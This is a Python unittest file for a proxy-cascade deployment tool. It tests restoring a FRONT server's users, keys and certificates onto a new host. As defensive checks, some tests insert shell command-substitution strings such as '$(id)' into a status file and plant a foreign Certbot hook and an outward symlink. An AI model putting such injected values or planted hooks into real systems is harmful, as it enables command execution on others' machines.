            self.hosts_path.read_text(encoding="utf-8"),
            self.entry_path.read_text(encoding="utf-8"),
            self.front_path.read_text(encoding="utf-8"),
            self.all_path.read_text(encoding="utf-8"),
            read_vault(self.vault_path),
        )


class RestoreTests(RestoreCase):
    def setUp(self) -> None:
        super().setUp()
        self.copy(state_archive())

    def test_new_server_takes_the_place_of_the_dead_front(self) -> None:
        share = self.front()["runtime_secrets_share_index"]
        self.assertTrue(self.restore())
        host = self.front()
        self.assertEqual(
            {key: host[key] for key in ("ansible_host", "ansible_user", "ansible_port", "ssh_listen_port",
                                        "security_allow_ssh_port_change", "runtime_secrets_share_index")},
            {"ansible_host": NEW, "ansible_user": "root", "ansible_port": 22, "ssh_listen_port": 56777,
             "security_allow_ssh_port_change": True, "runtime_secrets_share_index": share},
        )
        for stale in ("ansible_become_password", "ansible_become_method", "security_previous_ssh_port"):
            self.assertNotIn(stale, host)
        entry = deploy.load_yaml(self.entry_path)
        # ENTRY принимает новый сервер, а правило прежнего роль security уберёт по его адресу.
        self.assertEqual((entry["front_public_ipv4"], entry["front_previous_public_ipv4"]), (NEW, OLD))
        self.assertEqual(entry["front_replacement_state"], "restored")
        front = deploy.load_yaml(self.front_path)
        self.assertEqual(front["front_replacement_state"], "restored")
        self.assertNotEqual(front["front_active_id"], "front-1")
        # Домен, CDN, путь XHTTP не тронуты: профили и ссылки подписки прежние.
        self.assertEqual((front["front_origin_domain"], front["front_cdn_domain"], front["front_xhttp_path"]),
                         (ORIGIN, CDN, "/Path123"))
        vault = read_vault(self.vault_path)
        # Ключи обмена долями у нового сервера свои; состояние идёт из копии, не из Vault.
        self.assertEqual(vault["vault_runtime_exchange_private_keys"], {"entry-managed": "entry-x"})
        self.assertEqual(vault["vault_runtime_exchange_public_keys"], {"entry-managed": "entry-p"})
        self.assertNotIn("vault_front_vless_users", vault)
        self.assertEqual(vault["vault_front_kalimera_password"], "front-password")
        self.assertIs(deploy.load_yaml(self.all_path)["security_finalize_admin_access"], False)
        mark = deploy.pending_replacement(self.state_root)
        self.assertEqual((mark["slot"], mark["host"], mark["skip"]), ("front", "front-managed", []))
        self.assertEqual(self.events, ["bootstrap", f"forget {OLD}"])
        self.assertIn(f"FRONT восстанавливается на новом сервере ({OLD} → {NEW})", self.printed.call_args.args[0])
        text = " ".join(self.panel.call_args.args[1])
        self.assertIn(f"Домен {ORIGIN} остаётся прежним", text)
        self.assertIn("пользователей 2, ссылок подписки 1; сертификат действует до 20", text)
        self.assertIn("выдавать их заново не нужно", text)
        self.confirmed.assert_called_once_with("Восстановить FRONT на новом сервере", False)

    def test_copy_reaches_the_role_through_a_directory_in_this_run(self) -> None:
        self.restore()
        self.assertEqual(deploy.front_restore_arguments(), [])
        self.assertTrue(deploy.front_restored(self.production))
        self.assertTrue(deploy.prepare_front_restore_dir(self.state_root, self.vault_password))
        arguments = deploy.front_restore_arguments()
        self.assertEqual(arguments[0], "-e")
        directory = Path(json.loads(arguments[1])["front_restore_state_dir"])
        self.addCleanup(shutil.rmtree, directory, True)
        self.assertEqual(json.loads((directory / "state" / "users.json").read_text(encoding="utf-8")), USERS)
        self.assertTrue((directory / "letsencrypt.tar").is_file())
        self.assertEqual(directory.stat().st_mode & 0o077, 0)
        source = (ROOT / "scripts" / "lib" / "interactive_deploy.py").read_text(encoding="utf-8")
        runner = source[source.index("def ansible(\n"):source.index("# Операции, которые меняют сам отложенный сервер")]
        self.assertIn("    argv.extend(front_restore_arguments())\n", runner)

    def test_expired_certificate_stays_in_the_copy_and_off_the_new_server(self) -> None:
        self.copy(state_archive(letsencrypt=letsencrypt_archive(material=certificate(-2))))
        self.restore()
        text = " ".join(self.panel.call_args.args[1])
        self.assertIn("сертификат истёк или истекает", text)
        output = io.StringIO()
        with mock.patch("sys.stdout", output):
            self.assertTrue(deploy.prepare_front_restore_dir(self.state_root, self.vault_password))
        directory = Path(json.loads(deploy.front_restore_arguments()[1])["front_restore_state_dir"])
        self.addCleanup(shutil.rmtree, directory, True)
        self.assertIn("Копия состояния FRONT: сертификат истёк или истекает", output.getvalue())
        # Пользователи и ссылки переносятся, сертификат роль получит заново.
        self.assertTrue((directory / "state" / "users.json").is_file())
        self.assertFalse((directory / "letsencrypt.tar").exists())

    def test_refusal_or_wrong_record_changes_nothing(self) -> None:
        before = self.snapshot()
        with self.assertRaises(SystemExit) as stopped:
            self.restore(confirmations=(False,))
        self.assertEqual(stopped.exception.code, 0)
        # A-запись ещё указывает на прежний сервер: владелец меняет её и проверяет
        # снова либо останавливается. До записи в inventory дело не доходит.
        with self.assertRaises(SystemExit) as stopped:
            self.restore(resolved=(OLD,), retry=("-",))
        self.assertEqual(stopped.exception.code, 0)
        shown = " ".join(str(call.args[0]) for call in self.printed.call_args_list if call.args)
        self.assertIn(f"{ORIGIN} сейчас указывает на {OLD}, а новый сервер - {NEW}", shown)
        self.assertEqual(self.snapshot(), before)
        self.assertIsNone(deploy.pending_replacement(self.state_root))
        self.assertTrue(self.restore(resolved=(OLD, NEW), retry=("",)))
        self.assertEqual(self.front()["ansible_host"], NEW)

    def test_address_of_another_server_and_unfinished_replacement_are_refused(self) -> None:
        before = self.snapshot()
        for taken in ("192.0.2.10", "192.0.2.20"):
            with self.assertRaises(SystemExit) as stopped:
                self.restore(address=taken)
            self.assertIn("уже занят другим сервером каскада", str(stopped.exception))
        self.assertEqual(self.snapshot(), before)
        front = deploy.load_yaml(self.front_path)
        front["front_replacement_state"] = "prepared"
        deploy.yaml_write(self.front_path, front)
        with self.assertRaises(SystemExit) as stopped:
            self.restore()
        self.assertIn("--commit-front-replacement", str(stopped.exception))

    def test_safe_replacement_waits_until_the_restore_is_settled(self) -> None:
        self.restore()
        with self.assertRaises(SystemExit) as stopped:
            deploy.prepare_front_replacement(self.production, self.vault_password)
        self.assertIn("FRONT восстановлен на новом сервере, и CDN ещё не дошёл до него", str(stopped.exception))
        self.assertIn("kalimera-deploy --resume", str(stopped.exception))

    def test_reinstalled_server_on_the_same_address(self) -> None:
        self.assertTrue(self.restore(address=OLD, confirmations=(True, True), resolved=()))
        entry = deploy.load_yaml(self.entry_path)
        # Правило UFW прежнего сервера совпадает с новым: убирать нечего.
        self.assertNotIn("front_previous_public_ipv4", entry)
        self.assertEqual(self.events[0], f"forget {OLD}")
        self.assertEqual(self.confirmed.call_args.args[0],
                         "Адрес совпадает с прежним FRONT. Сервер переустановлен начисто")

    def test_front_that_still_answers_gives_a_fresh_copy_first(self) -> None:
        self.assertTrue(self.restore(silent=()))
        self.assertEqual(self.events[0], "copy")

    def test_key_only_server_and_sudo_user(self) -> None:
        self.assertTrue(self.restore(user="ubuntu", password=""))
        self.assertNotIn("bootstrap", self.events)
        self.assertNotIn("ansible_become_password", self.front())
        self.assertNotIn("vault_front_become_password", read_vault(self.vault_path))

    def test_silent_reserve_exit_needs_consent_and_a_fully_applied_inventory(self) -> None:
        self.enable()
        all_vars = deploy.load_yaml(self.all_path)
        all_vars["security_finalize_admin_access"] = True
        deploy.yaml_write(self.all_path, all_vars)
        hosts = deploy.load_yaml(self.hosts_path)
        hosts["all"]["children"]["exit"]["hosts"][deploy.STANDBY_EXIT_HOST].update(
            {"ansible_user": "kalimera", "ansible_port": 56777, "security_allow_ssh_port_change": False})
        deploy.yaml_write(self.hosts_path, hosts)
        start = deploy.cascade_state.inventory_digest(self.production)
        before = self.snapshot()
        with self.assertRaises(SystemExit) as stopped:
            self.restore(silent=(OLD, "198.51.100.7"), confirmations=(True, True), inventory_at_start=start)
        self.assertIn("только поверх inventory, применённого целиком", str(stopped.exception))
        deploy.cascade_state.remember_applied(
            self.state_root, {"id": "0123456789ab", "version": "4.0.0", "commit": "", "inventory": start}, "run")
        with self.assertRaises(SystemExit) as stopped:
            self.restore(silent=(OLD, "198.51.100.7"), confirmations=(True, False), inventory_at_start=start)
        self.assertEqual(stopped.exception.code, 0)
        self.assertEqual(self.snapshot(), before)
        self.assertTrue(self.restore(silent=(OLD, "198.51.100.7"), confirmations=(True, True),
                                     inventory_at_start=start))
        self.assertEqual(deploy.pending_replacement(self.state_root)["skip"], [deploy.STANDBY_EXIT_HOST])


class RestoreWithoutCopyTests(RestoreCase):
    def test_front_without_a_copy_is_installed_with_new_users_after_consent(self) -> None:
        before = self.snapshot()
        with self.assertRaises(SystemExit) as stopped:
            self.restore(confirmations=(True, False))
        self.assertEqual(stopped.exception.code, 0)
        self.assertEqual(self.snapshot(), before)
        self.assertEqual(self.confirmed.call_args.args[0],
                         "Копии состояния нет. Установить FRONT с новыми пользователями")
        text = " ".join(self.panel.call_args.args[1])
        self.assertIn("Копии состояния FRONT на этом ENTRY нет", text)
        self.assertIn("придётся выдать заново", text)
        self.assertTrue(self.restore(confirmations=(True, True)))
        self.assertEqual(self.front()["ansible_host"], NEW)
        # Раскладывать нечего: роль ставит FRONT как новый.
        self.assertFalse(deploy.prepare_front_restore_dir(self.state_root, self.vault_password))
        self.assertEqual(deploy.front_restore_arguments(), [])

    def test_cascade_without_front_is_told_how_to_connect_one(self) -> None:
        deploy.yaml_write(self.front_path, {"awg_node_role": "front"})
        with self.assertRaises(SystemExit) as stopped:
            self.restore()
        self.assertIn("kalimera-deploy --resume --enable-front", str(stopped.exception))

    def test_copy_that_does_not_open_stops_the_restore(self) -> None:
        self.copy(state_archive())
        stored, _status = deploy.front_state_location(self.state_root)
        stored.write_text("$ANSIBLE_VAULT;1.1;AES256\n00\n", encoding="ascii")
        before = self.snapshot()
        with self.assertRaises(SystemExit) as stopped:
            self.restore()
        self.assertIn("не открывается", str(stopped.exception))
        self.assertEqual(self.snapshot(), before)


class CdnTests(RestoreCase):
    """После восстановления CDN может ещё ходить по прежнему адресу origin-домена."""

    def setUp(self) -> None:
        super().setUp()
        self.copy(state_archive())
        self.restore()

    def settle(self, statuses: dict[str, object], wait: int = 0) -> tuple[bool, str]:
        asked: list[str] = []
        self.addresses: list[str] = []

        def status(url: str, timeout: float = 10.0, address: str = "") -> object:
            asked.append(url)
            self.addresses.append(address)
            value = statuses[url.split("/")[2]]
            return value.pop(0) if isinstance(value, list) and len(value) > 1 else (
                value[0] if isinstance(value, list) else value)

        output = io.StringIO()
        with mock.patch.object(deploy, "http_status", side_effect=status), \
                mock.patch.object(deploy.time, "sleep"), mock.patch("sys.stdout", output):
            result = deploy.settle_restored_front(self.production, wait)
        self.asked = asked
        return result, output.getvalue()

    def states(self) -> tuple[str, str]:
        return (deploy.load_yaml(self.entry_path)["front_replacement_state"],
                deploy.load_yaml(self.front_path)["front_replacement_state"])

    def test_cdn_that_reaches_the_new_server_returns_the_usual_state(self) -> None:
        result, output = self.settle({ORIGIN: 400, CDN: 400})
        self.assertTrue(result)
        self.assertEqual(self.states(), ("active", "active"))
        self.assertNotIn("front_previous_public_ipv4", deploy.load_yaml(self.entry_path))
        self.assertIn("проверка через CDN снова обязательна", output)
        # Один и тот же запрос на некэшируемый путь XHTTP: напрямую и через CDN.
        self.assertEqual(self.asked, [f"https://{ORIGIN}/Path123", f"https://{CDN}/Path123"])
        # Прямой запрос идёт на адрес нового сервера, что бы ни помнил резолвер;
        # запрос через CDN - по имени.
        self.assertEqual(self.addresses, [NEW, ""])
        self.assertNotIn("front_retired_public_ipv4s", deploy.load_yaml(self.entry_path))

    def test_cdn_on_the_old_address_keeps_the_restored_state(self) -> None:
        result, output = self.settle({ORIGIN: 400, CDN: 504})
        self.assertFalse(result)
        self.assertEqual(self.states(), ("restored", "restored"))
        self.assertIn("CDN ещё не дошёл до нового FRONT", output)
        self.assertIn("kalimera-deploy --resume", output)
        self.assertIn("источник в ресурсе CDN задан адресом", output)

    def test_run_waits_for_the_cdn_at_the_end_of_the_restore(self) -> None:
        result, output = self.settle({ORIGIN: 400, CDN: [504, 504, 400]}, wait=300)
        self.assertTrue(result)
        self.assertIn("Проверка: CDN ходит на новый FRONT (до 5 минут)", output)
        self.assertEqual(self.states(), ("active", "active"))

    def test_front_that_does_not_answer_says_nothing_about_the_cdn(self) -> None:
        # Восстановление ещё не закончено: сам сервер не отвечает, сравнить не с чем.
        for origin in (None, 502):
            result, output = self.settle({ORIGIN: origin, CDN: 504})
            self.assertFalse(result)
            self.assertEqual(output, "")
            self.assertEqual(self.states(), ("restored", "restored"))
        result, output = self.settle({ORIGIN: None, CDN: 504}, wait=1)
        self.assertIn("Новый FRONT не отвечает по HTTPS", output)

    def test_front_without_cdn_returns_at_once(self) -> None:
        front = deploy.load_yaml(self.front_path)
        front["front_access_modes"] = ["direct"]
        deploy.yaml_write(self.front_path, front)
        result, _output = self.settle({})
        self.assertTrue(result)
        self.assertEqual(self.asked, [])
        self.assertFalse(deploy.front_restored(self.production))

    def test_run_finishes_the_restore_and_refreshes_the_check_on_the_server(self) -> None:
        # Сам шаг - tests/test_front_standalone.py; здесь его место: после проверки
        # каскада и внутри блока, который отвечает за прерывание и ошибки применения.
        source = (ROOT / "scripts" / "lib" / "interactive_deploy.py").read_text(encoding="utf-8")
        call = "            finish_front_restore(repo, production, hosts_path, vault_password, final_variables)\n"
        self.assertEqual(source.count(call), 1)
        self.assertLess(source.index('"playbooks/finalize-monitoring.yml")\n'), source.index(call))
        self.assertTrue(source[source.index(call) + len(call):].startswith("        except KeyboardInterrupt:\n"))
        # Обычный запуск после восстановления сам проверяет CDN, но не ждёт его, и
        # только когда применение, начатое восстановлением, дошло до конца.
        self.assertIn("        if not args.restore_front and not front_restore_unfinished(state_root):\n"
                      "            settle_restored_front(production)\n", source)

    def test_interrupted_restore_keeps_taking_the_copy(self) -> None:
        # Применение остановилось до роли front: на новом сервере ничего нет. Раньше
        # следующий запуск сразу возвращал FRONT без CDN к обычному состоянию, роль
        # копию уже не получала и создавала новых пользователей, а копия на ENTRY
        # затем заменялась пустым состоянием нового сервера.
        self.assertTrue(deploy.front_restore_unfinished(self.state_root))
        self.assertFalse(deploy.front_restore_unfinished(None))
        # Запуск, применивший восстановление целиком, снимает отметку.
        deploy.forget_replacement(self.state_root)
        self.assertFalse(deploy.front_restore_unfinished(self.state_root))
        # Отметка замены EXIT к FRONT не относится.
        deploy.remember_replacement(self.state_root, self.production, slot="standby", host="exit-standby-managed")
        self.assertFalse(deploy.front_restore_unfinished(self.state_root))

    def test_second_restore_remembers_every_address_it_retired(self) -> None:
        # Новый сервер не ответил, восстановление повторено на третьем: правило
        # самого первого адреса на ENTRY тоже должно быть убрано.
        third = "203.0.113.71"
        self.assertEqual(deploy.load_yaml(self.entry_path)["front_retired_public_ipv4s"], [OLD])
        self.assertTrue(self.restore(address=third, resolved=(third,), silent=(NEW,)))
        entry = deploy.load_yaml(self.entry_path)
        self.assertEqual((entry["front_public_ipv4"], entry["front_previous_public_ipv4"]), (third, NEW))
        self.assertEqual(entry["front_retired_public_ipv4s"], [OLD, NEW])
        tasks = yaml.safe_load((ROOT / "roles/security/tasks/main.yml").read_text(encoding="utf-8"))
        task = next(item for item in tasks
                    if item.get("name") == "Удаление доступа прежних адресов FRONT после восстановления")
        self.assertEqual(task["loop"], "{{ front_retired_public_ipv4s | default([]) }}")
        self.assertIs(task["community.general.ufw"]["delete"], True)
        self.assertIn("item != front_public_ipv4 | default('')", task["when"])


class WiringTests(unittest.TestCase):
    """Команда в шлюзе и оболочке, задачи роли, проверки awg-health и cascade-check."""

    def test_command_needs_the_sudo_password_and_goes_alone(self) -> None:
        gateway = (ROOT / "roles/security/templates/kalimera-admin-command.sh.j2").read_text(encoding="utf-8")
        self.assertIn("'--resume --restore-front')\n                password_only \"kalimera-deploy $*\" ;;", gateway)
        shell = (ROOT / "roles/terminal/templates/kalimera-shell-tools.sh.j2").read_text(encoding="utf-8")
        self.assertIn("'--resume --restore-front')\n"
                      "                _kalimera_admin_password kalimera-deploy \"$@\" ;;", shell)
        menu = (ROOT / "roles/terminal/files/kalimera-menu.py").read_text(encoding="utf-8")
        self.assertIn('"kalimera-deploy --resume --restore-front"', menu)
        # Меню знает, что команда спросит пароль sudo.
        self.assertIn('flag in ("--replace-front", "--restore-front", ', menu)
        source = (ROOT / "scripts/lib/interactive_deploy.py").read_text(encoding="utf-8")
        self.assertIn('("--restore-front", args.restore_front),', source)
        # Замена с живым прежним сервером, который не отдал реестр, называет новую команду.
        self.assertIn("поставьте новый из копии на ENTRY: kalimera-deploy --resume --restore-front", source)

    def test_role_restores_the_state_before_it_would_create_a_new_one(self) -> None:
        tasks = yaml.safe_load((ROOT / "roles/front/tasks/main.yml").read_text(encoding="utf-8"))
        names = [task.get("name") for task in tasks]
        order = [
            "Восстановление: каталог Let's Encrypt из копии на ENTRY",
            "Проверка: TLS-сертификат origin-домена уже получен",
            "Получение: TLS-сертификат origin-домена (Certbot, webroot)",
            "Создание: каталог состояния Xray-core",
            "Восстановление: состояние VLESS из копии на ENTRY",
            "Восстановление: пара VLESS Encryption из копии на ENTRY",
            "Перенос: пара VLESS Encryption прежнего FRONT",
            "Генерация: пара VLESS Encryption (ML-KEM-768 + X25519)",
            "Инициализация: реестр VLESS-пользователей",
        ]
        positions = [names.index(name) for name in order]
        self.assertEqual(positions, sorted(positions))
        for name in (order[0], order[4], order[5]):
            task = tasks[names.index(name)]
            condition = " ".join(task["when"])
            self.assertIn("front_restore_state_dir | default('') | length > 0", condition)
            self.assertIn(" is file", condition)
            self.assertIs(task["no_log"], True)
        # Файл, который на сервере уже есть, копией не заменяется.
        for name in (order[4], order[5]):
            self.assertIs(tasks[names.index(name)]["ansible.builtin.copy"]["force"], False)
        self.assertEqual(tasks[names.index(order[0])]["ansible.builtin.unarchive"]["creates"],
                         "{{ front_origin_cert_path }}")
        check = " ".join(tasks[0]["ansible.builtin.assert"]["that"])
        self.assertIn("front_replacement_state in ['active', 'prepared', 'restored']", check)

    def test_role_and_installer_agree_on_the_state_files(self) -> None:
        defaults = yaml.safe_load((ROOT / "roles/front/defaults/main.yml").read_text(encoding="utf-8"))
        self.assertEqual(tuple(item["name"] for item in defaults["front_state_files"]), deploy.FRONT_STATE_FILES)
        self.assertEqual(defaults["front_restore_state_dir"], "")
        reader = (ROOT / "roles/front/tasks/read-state.yml").read_text(encoding="utf-8")
        self.assertIn("{% for item in front_state_files %}", reader)
        for name in ("front_vless_decryption_path", "front_vless_encryption_path", "front_letsencrypt_dir"):
            self.assertIn(name, reader)
        playbook = yaml.safe_load((ROOT / "playbooks/read-front-state.yml").read_text(encoding="utf-8"))[0]
        # Закрытые ключи читает root через become, а не команда без пароля.
        self.assertEqual((playbook["hosts"], playbook["become"]), ("front", True))

    def test_health_checks_the_restored_front_directly_and_the_cdn_as_a_note(self) -> None:
        health = (ROOT / "roles/health/templates/awg-health.sh.j2").read_text(encoding="utf-8")
        branch = health[health.index("{% elif front_replacement_state | default('active') == 'restored' %}"):]
        branch = branch[:branch.index("{% else %}")]
        self.assertIn("check 'аплинк packet-up без тела доходит до Xray восстановленного FRONT (напрямую)' \\\n"
                      "    front_uplink_reaches_xray {{ front_origin_domain | quote }}", branch)
        self.assertIn("check_minor 'аплинк packet-up через CDN доходит до Xray (GET без тела)' \\\n"
                      "    front_uplink_reaches_xray {{ front_cdn_domain | quote }}", branch)
        self.assertIn("*'восстановленного FRONT'*)", health)

    def test_cascade_check_reports_the_copy_on_entry(self) -> None:
        report = (ROOT / "roles/cascade_check/templates/kalimera-report.sh.j2").read_text(encoding="utf-8")
        self.assertIn("readonly front_copy_status=", report)
        self.assertIn("            check_controller_backup\n            check_front_copy\n", report)
        body = report[report.index("check_front_copy() {"):]
        body = body[:body.index("\n}\n")]
        for text in ("копии состояния FRONT на ENTRY нет", "копия состояния FRONT на ENTRY устарела",
                     "копия состояния FRONT на ENTRY сверена", "на ENTRY: controller-backup"):
            self.assertIn(text, body)


class ReportRowTests(unittest.TestCase):
    """Строка cascade-check о копии: настоящий bash на сформированном шаблоне."""

    def setUp(self) -> None:
        import test_controller_backup

        self.helpers = test_controller_backup
        self.bash = test_controller_backup.bash_path()
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.dir = Path(directory.name)

    def row(self, line: str | None, **variables: object) -> str:
        values = {
            "awg_node_role": "entry", "runtime_secrets_enabled": True, "front_relay_enabled": True,
            "runtime_secrets_controller_vault_password_path": "/root/.config/awg-iac/production-vault.pass",
            "awg_controller_backup_dir": str(self.dir), **variables,
        }
        if line is not None:
            (self.dir / "front-state").write_text(line + "\n", encoding="utf-8")
        script = self.dir / "kalimera-report"
        script.write_text(self.helpers.render(self.helpers.REPORT, **values), encoding="utf-8")
        result = subprocess.run([self.bash, "-c", f"source {script}\ncheck_front_copy\n"],
                                capture_output=True, text=True, timeout=30, check=False)
        self.assertEqual(result.returncode, 0, result.stderr)
        return result.stdout

    @staticmethod
    def line(age_days: float = 0, users: object = 2, links: object = 1) -> str:
        import time

        return "\t".join((str(int(time.time() - age_days * 86400)), "2026-12-21 06:41 UTC", str(users),
                          str(links), "a" * 64))

    def test_fresh_copy_is_ok_and_says_what_it_holds(self) -> None:
        self.assertEqual(
            self.row(self.line()),
            "ENTRY\tOK\tкопия состояния FRONT на ENTRY сверена\t2026-12-21 06:41 UTC: пользователей 2, "
            "ссылок подписки 1\t\t\n",
        )

    def test_missing_or_stale_copy_is_a_warning_with_the_command(self) -> None:
        output = self.row(None)
        self.assertTrue(output.startswith("ENTRY\tWARN\tкопии состояния FRONT на ENTRY нет\t\t"), output)
        self.assertIn("на ENTRY: controller-backup", output)
        output = self.row(self.line(age_days=4))
        self.assertIn("\tWARN\tкопия состояния FRONT на ENTRY устарела\t2026-12-21 06:41 UTC\t", output)
        # Файл с мусором вместо времени - то же, что отсутствие копии.
        self.assertIn("копии состояния FRONT на ENTRY нет", self.row("$(id)\tx\t1\t1\tz"))

    def test_no_row_without_front_or_without_a_local_controller(self) -> None:
        self.assertEqual(self.row(None, front_relay_enabled=False), "")
        self.assertEqual(self.row(None, runtime_secrets_controller_vault_password_path=""), "")

    def test_text_of_the_status_file_is_never_executed(self) -> None:
        marker = self.dir / "executed"
        output = self.row(self.line(users=f"$(touch {marker})", links="`id`"))
        self.assertFalse(marker.exists())
        self.assertIn(f"пользователей $(touch {marker}), ссылок подписки `id`", output)


ANSIBLE_PLAYBOOK = shutil.which("ansible-playbook") or next(
    (str(candidate) for candidate in [Path(sys.executable).with_name("ansible-playbook")] if candidate.is_file()), "")


@unittest.skipUnless(ANSIBLE_PLAYBOOK and os.name != "nt", "нужен ansible-playbook")
class RealAnsibleTests(unittest.TestCase):
    """Настоящий Ansible на задачах роли: архив снимается с одного каталога и раскладывается в другой."""

    def setUp(self) -> None:
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.work = Path(directory.name)
        self.old = self.work / "old"
        self.new = self.work / "new"
        for base in (self.old, self.new):
            (base / "xray").mkdir(parents=True)
        self.addCleanup(setattr, deploy, "FRONT_RESTORE_DIR", None)

    def variables(self, base: Path, **extra: object) -> dict:
        names = ("users.json", "subscriptions.json", "direct.json", "reserves.json", "profile-sets.json",
                 "exports.json")
        return {
            "front_relay_enabled": True, "front_vless_encryption_enabled": True,
            "front_state_files": [{"name": name, "path": str(base / "xray" / name)} for name in names],
            "front_vless_decryption_path": str(base / "xray" / "vless-decryption"),
            "front_vless_encryption_path": str(base / "xray" / "vless-encryption"),
            "front_letsencrypt_dir": str(base / "letsencrypt"),
            "front_origin_cert_path": str(base / "letsencrypt" / "live" / ORIGIN / "fullchain.pem"),
            **extra,
        }

    def play(self, tasks: list, variables: dict) -> str:
        for task in tasks:
            for key, value in task.items():
                if key.startswith("ansible.builtin.") and isinstance(value, dict):
                    value.pop("owner", None)
                    value.pop("group", None)
            task.pop("no_log", None)
        document = [{"name": "Стенд", "hosts": "localhost", "connection": "local", "gather_facts": False,
                     "vars": variables, "tasks": tasks}]
        path = self.work / "play.yml"
        path.write_text(yaml.safe_dump(document, allow_unicode=True, sort_keys=False), encoding="utf-8")
        environment = dict(os.environ, ANSIBLE_NOCOLOR="1", ANSIBLE_LOCALHOST_WARNING="False",
                           ANSIBLE_INVENTORY_UNPARSED_WARNING="False", ANSIBLE_HOME=str(self.work / "home"),
                           ANSIBLE_LOCAL_TEMP=str(self.work / "tmp"), ANSIBLE_REMOTE_TEMP=str(self.work / "tmp"))
        result = subprocess.run([ANSIBLE_PLAYBOOK, "-i", "localhost,", str(path)], capture_output=True, text=True,
                                cwd=self.work, env=environment, timeout=300, check=False)
        self.assertEqual(result.returncode, 0, (result.stdout + result.stderr)[-2500:])
        return result.stdout

    def restore_tasks(self) -> list:
        tasks = yaml.safe_load((ROOT / "roles/front/tasks/main.yml").read_text(encoding="utf-8"))
        return [task for task in tasks if str(task.get("name", "")).startswith("Восстановление: ")
                and "из копии на ENTRY" in task["name"] or task.get("name") ==
                "Восстановление: каталог Let's Encrypt существует"]

    def test_state_read_from_one_server_is_restored_on_another(self) -> None:
        # Прежний FRONT: файлы состояния, пара и каталог Let's Encrypt со ссылками.
        (self.old / "xray" / "users.json").write_text(json.dumps(USERS), encoding="utf-8")
        (self.old / "xray" / "subscriptions.json").write_text(json.dumps(TOKENS), encoding="utf-8")
        (self.old / "xray" / "vless-decryption").write_text(PAIR["decryption"] + "\n", encoding="utf-8")
        (self.old / "xray" / "vless-encryption").write_text(PAIR["encryption"] + "\n", encoding="utf-8")
        for path, content in letsencrypt_tree().items():
            target = self.old / "letsencrypt" / path
            target.parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, tuple):
                os.symlink(content[0], target)
            else:
                target.write_text(content, encoding="utf-8")
        # Прежний сервер мог быть в чужих руках: команда для Certbot и ссылка наружу.
        outside = self.work / "outside"
        outside.mkdir()
        hook = self.old / "letsencrypt" / "renewal-hooks" / "pre" / "own"
        hook.parent.mkdir(parents=True)
        hook.write_text("#!/bin/sh\nid\n", encoding="utf-8")
        os.symlink(str(outside), self.old / "letsencrypt" / "out")

        output = self.work / "fetched"
        output.mkdir()
        reader = yaml.safe_load((ROOT / "roles/front/tasks/read-state.yml").read_text(encoding="utf-8"))
        self.play(reader, self.variables(
            self.old, front_state_staging_dir=str(self.work), front_state_output_dir=str(output),
            front_state_archive_path=str(self.work / "front-state.tgz")))
        self.assertFalse((self.work / "front-state.tgz").exists(), "временный архив на сервере удалён")
        self.assertEqual(list(self.work.glob("kalimera-front-state.*")), [], "каталог сборки удалён")
        state = deploy.parse_front_state((output / "front-state.tgz").read_bytes(), ORIGIN)
        self.assertEqual((state.users, state.links), (2, 1))
        self.assertEqual(state.pair, PAIR)
        self.assertEqual(sorted(state.files), ["subscriptions.json", "users.json"])
        self.assertEqual(state.certificate_note, "")

        # Новый сервер: на нём уже есть свой файл правок - копия его не заменяет.
        unpacked = self.work / "unpacked"
        unpacked.mkdir()
        deploy.unpack_front_state(state, unpacked)
        (self.new / "xray" / "subscriptions.json").write_text("{\"kept\": true}", encoding="utf-8")
        log = self.play(self.restore_tasks(), self.variables(self.new, front_restore_state_dir=str(unpacked)))
        self.assertEqual(json.loads((self.new / "xray" / "users.json").read_text(encoding="utf-8")), USERS)
        self.assertEqual((self.new / "xray" / "subscriptions.json").read_text(encoding="utf-8"), "{\"kept\": true}")
        self.assertEqual((self.new / "xray" / "vless-encryption").read_text(encoding="utf-8"),
                         PAIR["encryption"] + "\n")
        restored = self.new / "letsencrypt" / "live" / ORIGIN / "fullchain.pem"
        self.assertTrue(restored.is_symlink(), "ссылки live -> archive на месте: без них Certbot не продлит")
        self.assertEqual(restored.read_text(encoding="utf-8"), VALID_CERTIFICATE[0] * 2)
        key = self.new / "letsencrypt" / "archive" / ORIGIN / "privkey1.pem"
        self.assertEqual(key.read_text(encoding="utf-8"), VALID_CERTIFICATE[1])
        self.assertEqual(key.stat().st_mode & 0o777, 0o600)
        # На новом сервере только собранный заново каталог: чужой команды и ссылки наружу нет.
        found = sorted(path.relative_to(self.new / "letsencrypt").as_posix()
                       for path in (self.new / "letsencrypt").rglob("*"))
        self.assertEqual(found, REBUILT)
        self.assertEqual(list(outside.iterdir()), [])
        # Файла, которого не было на прежнем сервере, нет и в копии: задача его пропускает.
        self.assertIn("skipping: [localhost] => (item=reserves.json)", log)
        self.assertIn("changed: [localhost] => (item=users.json)", log)
        self.assertIn("ok: [localhost] => (item=subscriptions.json)", log)
        # Повторный запуск ничего не меняет: сертификат на месте, файлы на месте.
        again = self.play(self.restore_tasks(), self.variables(self.new, front_restore_state_dir=str(unpacked)))
        self.assertIn("changed=0", again)

    def test_ordinary_run_without_a_copy_skips_the_restore(self) -> None:
        log = self.play(self.restore_tasks(), self.variables(self.new))
        self.assertIn("changed=0", log)
        self.assertEqual(list((self.new / "xray").iterdir()), [])
        self.assertFalse((self.new / "letsencrypt").exists())


if __name__ == "__main__":
    unittest.main()
